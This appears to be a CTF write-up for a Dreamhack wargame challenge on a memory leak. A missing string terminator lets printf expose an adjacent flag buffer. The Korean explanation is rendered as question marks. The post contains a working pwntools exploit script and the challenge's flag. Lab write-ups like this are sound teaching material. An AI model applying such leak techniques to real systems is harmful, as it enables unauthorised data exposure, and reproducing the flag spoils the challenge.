---
title: "[Dreamhack] memory_leakage Write-Up"
date: 2026-12-04 21:09:40 +0900
categories: [CTF / Wargame, System Hacking]
tags: [dreamhack, system-hacking, writeup]
toc: true
---

## ?? ??

- [Dreamhack ?? ???](https://dreamhack.io/wargame/challenges/69)
- ?? ??: `memory_leakage.c`

## ?? ? ??

`my_page`? `name[16]`? `age`? ????. 16???? ?? ???? `name`? ? ?? ??? ??, `printf("%s", my_page.name)`? ? ????? ????. ???? `name` ?? `age`, ??? `flag_buf`? ?? ??. ??? `age`? ? ???? ?? `-1`? ?? ? flag? ?? ????.

```python
from pwn import *

p = remote("host3.dreamhack.games", 15218)

def join(name, age):
    p.sendlineafter(b"> ", b"1")
    p.sendafter(b"Name: ", name)
    p.sendlineafter(b"Age: ", str(age).encode())

def give_flag():
    p.sendlineafter(b"> ", b"3")

def print_info():
    p.sendlineafter(b"> ", b"2")
    p.recvuntil(b"Name: ")
    return p.recvline()

join(b"A" * 16, -1)
give_flag()
leak = print_info()
print(leak[16 + 4:])
```

### Flag (???? ??? ?? ??)

`DH{a77ae81944bbbe70adb10d98dc191379}`{: .flag-spoiler }
